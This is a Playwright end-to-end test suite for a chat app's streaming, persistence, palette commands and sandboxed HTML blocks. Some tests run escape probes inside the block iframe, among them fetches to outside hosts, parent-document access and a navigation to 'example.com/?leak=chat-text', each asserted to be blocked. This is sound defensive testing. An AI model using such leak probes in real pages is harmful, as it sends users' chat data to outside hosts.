"""Browser tests against the real app, not the API stub.

The real FastAPI app runs on a temp database with the `openrouter` backend.
`OPENROUTER_BASE_URL` points at a fake provider in this process, so the whole
path is exercised (routes, agent loop, persistence, SSE, frontend) and no
model is called.
"""

from __future__ import annotations

import contextlib
import importlib.util
import json
import os
import re
import threading
import time
from collections.abc import AsyncIterator, Iterator
from pathlib import Path
from typing import Any

import pytest
import uvicorn
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, StreamingResponse
from playwright.sync_api import Frame, Page, expect

from tests_e2e.conftest import _free_port

_REPLY_CHUNKS = [
    "High water is at **06:42**.\n\n",
    "- Springs on the 14th\n",
    "- Neaps on the 21st\n",
]
_ANALYSIS = {"topic": "Tide tables for Whitby", "classification": "Other"}
# A user message with this phrase gets a tool call that makes a block.
_BLOCK_MARKER = "make a block"
_BLOCK_ARGS = json.dumps(
    {"title": "Harbour clock", "html": "<!doctype html><h1>Harbour clock</h1>"}
)
_BLOCK_REPLY = "The harbour clock is above."


def _tool_call_chunks() -> list[dict[str, Any]]:
    """A streamed call to create_html_block, its arguments in two pieces."""
    first = {
        "index": 0,
        "id": "call_e2e",
        "type": "function",
        "function": {"name": "mcp__local__create_html_block", "arguments": _BLOCK_ARGS[:20]},
    }
    rest = {"index": 0, "function": {"arguments": _BLOCK_ARGS[20:]}}
    return [
        {"id": "gen-e2e", "choices": [{"delta": {"tool_calls": [first]}}]},
        {"id": "gen-e2e", "choices": [{"delta": {"tool_calls": [rest]}}]},
        {"id": "gen-e2e", "choices": [{"delta": {}, "finish_reason": "tool_calls"}]},
    ]


def _reply_chunks(messages: list[dict[str, Any]]) -> list[dict[str, Any]]:
    last = messages[-1]
    if last["role"] == "tool":
        texts = [_BLOCK_REPLY]
    elif _BLOCK_MARKER in str(last.get("content")):
        return _tool_call_chunks()
    else:
        texts = _REPLY_CHUNKS
    return [{"id": "gen-e2e", "choices": [{"delta": {"content": text}}]} for text in texts]


def _fake_provider() -> FastAPI:
    """Just enough of the OpenRouter chat-completions API for a few scripted replies."""
    app = FastAPI()

    @app.post("/chat/completions", response_model=None)
    async def completions(request: Request) -> StreamingResponse | JSONResponse:
        body: dict[str, Any] = await request.json()
        if not body.get("stream"):
            # The ally side-model call. It wants strict JSON back.
            return JSONResponse({"choices": [{"message": {"content": json.dumps(_ANALYSIS)}}]})

        async def stream() -> AsyncIterator[bytes]:
            for chunk in _reply_chunks(body["messages"]):
                yield f"data: {json.dumps(chunk)}\n\n".encode()
            usage = {"id": "gen-e2e", "choices": [], "usage": {"total_tokens": 42}}
            yield f"data: {json.dumps(usage)}\n\n".encode()
            yield b"data: [DONE]\n\n"

        return StreamingResponse(stream(), media_type="text/event-stream")

    return app


def _seed_demo_chats(db_path: Path, backup_dir: Path) -> Any:
    """Run scripts/seed_demo_blocks.py: two chats with HTML blocks, no model calls."""
    path = Path(__file__).resolve().parent.parent / "scripts" / "seed_demo_blocks.py"
    spec = importlib.util.spec_from_file_location("seed_demo_blocks", path)
    assert spec is not None
    assert spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    # seed() starts its own event loop. Playwright already runs one on this thread.
    worker = threading.Thread(target=module.seed, args=(db_path, backup_dir))
    worker.start()
    worker.join()
    return module


def _serve(app: FastAPI | str, port: int) -> uvicorn.Server:
    server = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=port, log_level="error"))
    threading.Thread(target=server.run, daemon=True).start()
    deadline = time.monotonic() + 10.0
    while not server.started and time.monotonic() < deadline:
        time.sleep(0.02)
    if not server.started:
        raise RuntimeError(f"server on port {port} failed to start within 10s")
    return server


@contextlib.contextmanager
def real_app(data_dir: Path, **extra_env: str) -> Iterator[str]:
    """Run the real app on a temp database and yield its URL."""
    provider_port, app_port = _free_port(), _free_port()
    env = {
        "AGENT_BACKEND": "openrouter",
        "OPENROUTER_API_KEY": "e2e-not-a-key",
        "OPENROUTER_BASE_URL": f"http://127.0.0.1:{provider_port}",
        "CONVERSATIONS_DB_PATH": str(data_dir / "conversations.db"),
        "BLOCKS_BACKUP_DIR": str(data_dir / "block-backups"),
        **extra_env,
    }
    saved = {key: os.environ.get(key) for key in env}
    os.environ.update(env)
    _seed_demo_chats(data_dir / "conversations.db", data_dir / "block-backups")
    provider = _serve(_fake_provider(), provider_port)
    # Settings are read from the environment when the app starts.
    from app.main import create_app

    app = _serve(create_app(), app_port)
    try:
        yield f"http://127.0.0.1:{app_port}"
    finally:
        app.should_exit = True
        provider.should_exit = True
        for key, value in saved.items():
            if value is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = value


@pytest.fixture(scope="module")
def app_url(tmp_path_factory: pytest.TempPathFactory) -> Iterator[str]:
    # Check-ins depend on the time of day. They have their own module.
    with real_app(tmp_path_factory.mktemp("mop"), ALLY_CHECKINS="off") as url:
        yield url


def test_a_turn_streams_persists_and_titles_the_chat(page: Page, app_url: str) -> None:
    page.goto(f"{app_url}/")
    expect(page.locator("#model-line")).to_contain_text("openrouter")

    page.locator("#composer-input").fill("When is high water?")
    page.locator("#composer-input").press("Enter")

    bubble = page.locator(".bubble.assistant")
    expect(bubble.locator("strong")).to_have_text("06:42")
    expect(bubble.locator("li")).to_have_text(["Springs on the 14th", "Neaps on the 21st"])
    expect(page.locator("#composer-send")).to_have_text("Send")

    # The ally analysis names the chat and fills the panel.
    expect(page.locator("#session-list li.active")).to_have_text(_ANALYSIS["topic"])
    expect(page.locator("#ally-topic")).to_have_text(_ANALYSIS["topic"])
    expect(page.locator("#ally-length")).to_have_text("15/4W (A/U), 2M")

    # Everything came from the database, not from page state.
    page.reload()
    expect(page.locator(".bubble.user")).to_have_text(["When is high water?"])
    expect(page.locator(".bubble.assistant li")).to_have_count(2)


def test_security_headers_on_the_shell(page: Page, app_url: str) -> None:
    response = page.goto(f"{app_url}/")
    assert response is not None
    headers = response.headers
    assert headers["x-frame-options"] == "DENY"
    assert headers["x-content-type-options"] == "nosniff"
    assert "script-src 'self'" in headers["content-security-policy"]


def test_the_app_runs_clean_under_its_own_csp(page: Page, app_url: str) -> None:
    """A CSP violation is a console error. A full tour of the UI must log none."""
    problems: list[str] = []
    page.on("console", lambda m: problems.append(m.text) if m.type == "error" else None)
    page.on("pageerror", lambda e: problems.append(str(e)))

    _open_chat(page, app_url, "Boids flocking simulation")
    expect(page.frame_locator(".block-card iframe").first.locator("canvas")).to_be_visible()
    page.locator("#new-chat").click()
    page.locator("#composer-input").fill("When is high water?\nline two\nline three")
    page.locator("#composer-input").press("Enter")
    expect(page.locator(".bubble.assistant li")).to_have_count(2)
    page.locator("#random-words").click()
    page.keyboard.press("Control+Shift+P")
    page.locator("#palette-input").fill("//water")
    expect(page.locator("#palette-list .match-exact").first).to_be_visible()
    page.keyboard.press("Enter")
    expect(page.locator(".bubble.user").first).to_be_visible()

    assert problems == []


# --- HTML blocks, on the seeded demo chats (specs/html-blocks/spec.md) ---

BOIDS_ID = "de70b10c0001"


def _open_chat(page: Page, app_url: str, title: str) -> None:
    page.goto(f"{app_url}/")
    page.locator("#session-list li", has_text=title).click()
    expect(page.locator(".bubble.user").first).to_be_visible()


def test_block_runs_inline_in_a_sandboxed_frame(page: Page, app_url: str) -> None:
    _open_chat(page, app_url, "Boids flocking simulation")

    cards = page.locator(".block-card")
    expect(cards).to_have_count(2)
    expect(cards.locator(".block-title")).to_have_text(["Boids", "Boids with a hawk"])
    expect(cards.nth(0).locator(".block-version")).to_have_text("v1 (latest v2)")
    expect(cards.nth(1).locator(".block-version")).to_have_text("v2")

    frame_el = cards.nth(1).locator("iframe")
    expect(frame_el).to_have_attribute("src", f"/b/{BOIDS_ID}/v/2?frame=1")
    assert "allow-same-origin" not in (frame_el.get_attribute("sandbox") or "")

    # The block really runs: its script drew a canvas.
    frame = cards.nth(1).frame_locator("iframe")
    expect(frame.locator("canvas")).to_be_visible()


def test_block_cannot_reach_mop_or_the_network(page: Page, app_url: str) -> None:
    _open_chat(page, app_url, "Boids flocking simulation")
    frame = _block_frame(page, nth=1)

    assert frame.evaluate("() => self.origin") == "null"
    probe = """async (url) => {
        try { await fetch(url); return "reached"; } catch (e) { return "blocked"; }
    }"""
    assert frame.evaluate(probe, f"{app_url}/api/sessions") == "blocked"
    assert frame.evaluate(probe, "https://example.com/") == "blocked"
    storage = """() => {
        try { localStorage.setItem("k", "v"); return "open"; } catch (e) { return "blocked"; }
    }"""
    assert frame.evaluate(storage) == "blocked"
    # The frame cannot reach into the page that embeds it.
    parent = """() => {
        try { return String(parent.document.title); } catch (e) { return "blocked"; }
    }"""
    assert frame.evaluate(parent) == "blocked"


def _block_frame(page: Page, nth: int = 0) -> Frame:
    handle = page.locator("iframe").nth(nth).element_handle()
    assert handle is not None
    frame = handle.content_frame()
    assert frame is not None
    frame.wait_for_selector("canvas")
    return frame


def test_block_permalink_opens_in_a_viewer_page(page: Page, app_url: str) -> None:
    """As a tab, the block is still inside a sandboxed frame on a page mop controls."""
    response = page.goto(f"{app_url}/b/{BOIDS_ID}")
    assert response is not None
    assert response.status == 200
    assert "frame-src 'self'" in response.headers["content-security-policy"]
    expect(page).to_have_title("Boids with a hawk \u00b7 mop block")

    frame = _block_frame(page)
    assert frame.evaluate("() => self.origin") == "null"
    # The frame fills the tab.
    box = page.locator("iframe").bounding_box()
    viewport = page.viewport_size
    assert box is not None
    assert viewport is not None
    assert (box["width"], box["height"]) == (viewport["width"], viewport["height"])


@pytest.mark.parametrize("where", ["inline", "viewer"])
def test_block_cannot_navigate_itself_off_mop(page: Page, app_url: str, where: str) -> None:
    """Navigation is the one channel a frame's own CSP cannot close. The parent's does."""
    outside: list[str] = []
    page.on("request", lambda r: outside.append(r.url) if "example.com" in r.url else None)
    if where == "inline":
        _open_chat(page, app_url, "Boids flocking simulation")
    else:
        page.goto(f"{app_url}/b/{BOIDS_ID}")
    frame = _block_frame(page)

    frame.evaluate("() => { location.href = 'https://example.com/?leak=chat-text'; }")
    page.wait_for_timeout(1000)

    assert outside == []
    assert "example.com" not in frame.url


def test_block_stop_run_and_star(page: Page, app_url: str) -> None:
    _open_chat(page, app_url, "Pomodoro interval timer")
    card = page.locator(".block-card")
    expect(card).to_have_count(1)
    # The seed data stars this block. The card learns that from the server.
    star = card.get_by_role("button", name=re.compile("Star"))
    expect(star).to_have_attribute("aria-pressed", "true")

    card.get_by_role("button", name="Stop").click()
    expect(card.locator("iframe")).to_have_count(0)
    expect(card.locator(".block-idle")).to_have_text("Stopped.")
    card.get_by_role("button", name="Run").click()
    expect(card.locator("iframe")).to_have_count(1)

    star.click()
    expect(star).to_have_attribute("aria-pressed", "false")
    page.reload()
    expect(card.get_by_role("button", name=re.compile("Star"))).to_have_attribute(
        "aria-pressed", "false"
    )


def test_allow_button_grants_the_chat_access(page: Page, app_url: str) -> None:
    _open_chat(page, app_url, "Pomodoro interval timer")
    prompt = page.locator(".block-request")
    expect(prompt).to_contain_text("Boids with a hawk")
    allow = prompt.get_by_role("button")
    expect(allow).to_have_text("Allow this chat to see it")
    expect(allow).to_be_enabled()

    allow.click()
    expect(allow).to_have_text("Allowed")
    expect(allow).to_be_disabled()
    expect(page.locator("#composer-input")).to_have_value("Allowed: Boids with a hawk.")

    # The grant is stored on the server, so a reload still shows it.
    page.reload()
    expect(page.locator(".block-request button")).to_have_text("Allowed")


# --- Chat rename and delete, the blocks list (palette) ---


def _new_chat_with_title(page: Page, app_url: str, title: str) -> None:
    page.goto(f"{app_url}/")
    page.locator("#new-chat").click()
    expect(page.locator("#session-list li.active")).to_have_count(1)
    _run_command(page, "rename")
    page.locator("#palette-input").fill(title)
    page.keyboard.press("Enter")
    expect(page.locator("#session-list li.active")).to_have_text(title)


def _run_command(page: Page, text: str) -> None:
    page.locator("#open-palette").click()
    page.locator("#palette-input").fill(text)
    page.keyboard.press("Enter")


def test_rename_chat_from_the_palette(page: Page, app_url: str) -> None:
    _new_chat_with_title(page, app_url, "Harbour notes")
    expect(page.locator("#palette")).to_be_hidden()

    # The rename prompt starts from the current title.
    _run_command(page, "rename")
    expect(page.locator("#palette-input")).to_have_value("Harbour notes")
    page.locator("#palette-input").fill("Harbour notes, revised")
    expect(page.locator("#palette-list li")).to_have_text(
        ["Rename to \u201cHarbour notes, revised\u201d"]
    )
    page.keyboard.press("Enter")

    page.reload()
    expect(page.locator("#session-list li.active")).to_have_text("Harbour notes, revised")


def test_delete_chat_needs_a_second_step(page: Page, app_url: str) -> None:
    _new_chat_with_title(page, app_url, "Throwaway")
    chats = page.locator("#session-list li", has_text="Throwaway")

    # Enter on the first row is Cancel.
    _run_command(page, "delete chat")
    expect(page.locator("#palette-list li").first).to_have_text("Cancel")
    page.keyboard.press("Enter")
    expect(page.locator("#palette")).to_be_hidden()
    expect(chats).to_have_count(1)

    _run_command(page, "delete chat")
    page.keyboard.press("ArrowDown")
    expect(page.locator('#palette-list li[aria-selected="true"]')).to_contain_text(
        "Delete \u201cThrowaway\u201d"
    )
    page.keyboard.press("Enter")

    expect(chats).to_have_count(0)
    expect(page.locator("#session-list li.active")).to_have_count(0)
    assert page.evaluate("() => location.hash") == ""
    page.reload()
    expect(page.locator("#session-list li").first).to_be_visible()
    expect(chats).to_have_count(0)


def test_rename_and_delete_are_hidden_without_an_open_chat(page: Page, app_url: str) -> None:
    page.goto(f"{app_url}/")
    expect(page.locator("#session-list li").first).to_be_visible()
    page.locator("#open-palette").click()
    page.locator("#palette-input").fill("chat\u2026")
    expect(page.locator("#palette-list li")).to_have_text(["No matching commands"])


def test_blocks_list_opens_the_permalink(page: Page, app_url: str) -> None:
    page.goto(f"{app_url}/")
    _run_command(page, "blocks")
    expect(page.locator("#palette-input")).to_have_value("#")
    expect(page.locator("#palette-list .palette-label")).to_have_text(
        ["Interval timer", "Boids with a hawk"]
    )

    page.locator("#palette-input").fill("#boids")
    expect(page.locator("#palette-list .palette-label")).to_have_text(["Boids with a hawk"])
    expect(page.locator("#palette-list .palette-meta")).to_contain_text("v2")
    with page.context.expect_page() as opened:
        page.keyboard.press("Enter")
    viewer = opened.value
    viewer.wait_for_load_state()
    assert viewer.url.endswith(f"/b/{BOIDS_ID}")
    expect(viewer).to_have_title("Boids with a hawk \u00b7 mop block")


# --- Tool use on the openrouter backend. Last: it adds a block to the blocks list. ---


def test_a_tool_call_makes_a_block_live_and_in_history(page: Page, app_url: str) -> None:
    page.goto(f"{app_url}/")
    page.locator("#new-chat").click()
    page.locator("#composer-input").fill(f"Please {_BLOCK_MARKER} with a clock")
    page.locator("#composer-input").press("Enter")

    card = page.locator(".block-card")
    expect(card).to_have_count(1)
    expect(card.locator(".block-title")).to_have_text("Harbour clock")
    expect(card.frame_locator("iframe").locator("h1")).to_have_text("Harbour clock")
    # The follow-up text comes after the card.
    expect(page.locator(".block-card + .bubble.assistant")).to_have_text(_BLOCK_REPLY)
    expect(page.locator("#composer-send")).to_have_text("Send")

    page.reload()
    expect(page.locator(".bubble.user")).to_have_text([f"Please {_BLOCK_MARKER} with a clock"])
    card = page.locator(".block-card")
    expect(card).to_have_count(1)
    expect(card.frame_locator("iframe").locator("h1")).to_have_text("Harbour clock")
    expect(page.locator(".block-card + .bubble.assistant")).to_have_text(_BLOCK_REPLY)


def test_web_switches_match_what_the_backend_can_do(page: Page, app_url: str) -> None:
    """openrouter has no web search. The UI must not pretend it has."""
    page.goto(f"{app_url}/")
    line = page.locator("#model-line")
    expect(line).to_contain_text("offline")

    page.locator("#open-palette").click()
    page.locator("#palette-input").fill("toggle web")
    expect(page.locator("#palette-list li")).to_have_text(["Toggle Web Fetch (off -> on)"])
    page.keyboard.press("Enter")
    expect(line).to_contain_text("web: fetch")

    page.locator("#new-chat").click()
    with page.expect_request(lambda r: r.method == "POST" and r.url.endswith("/messages")) as req:
        page.locator("#composer-input").fill("When is high water?")
        page.locator("#composer-input").press("Enter")
    body = json.loads(req.value.post_data or "{}")
    assert (body["web_search"], body["web_fetch"]) == (False, True)
    expect(page.locator("#composer-send")).to_have_text("Send")
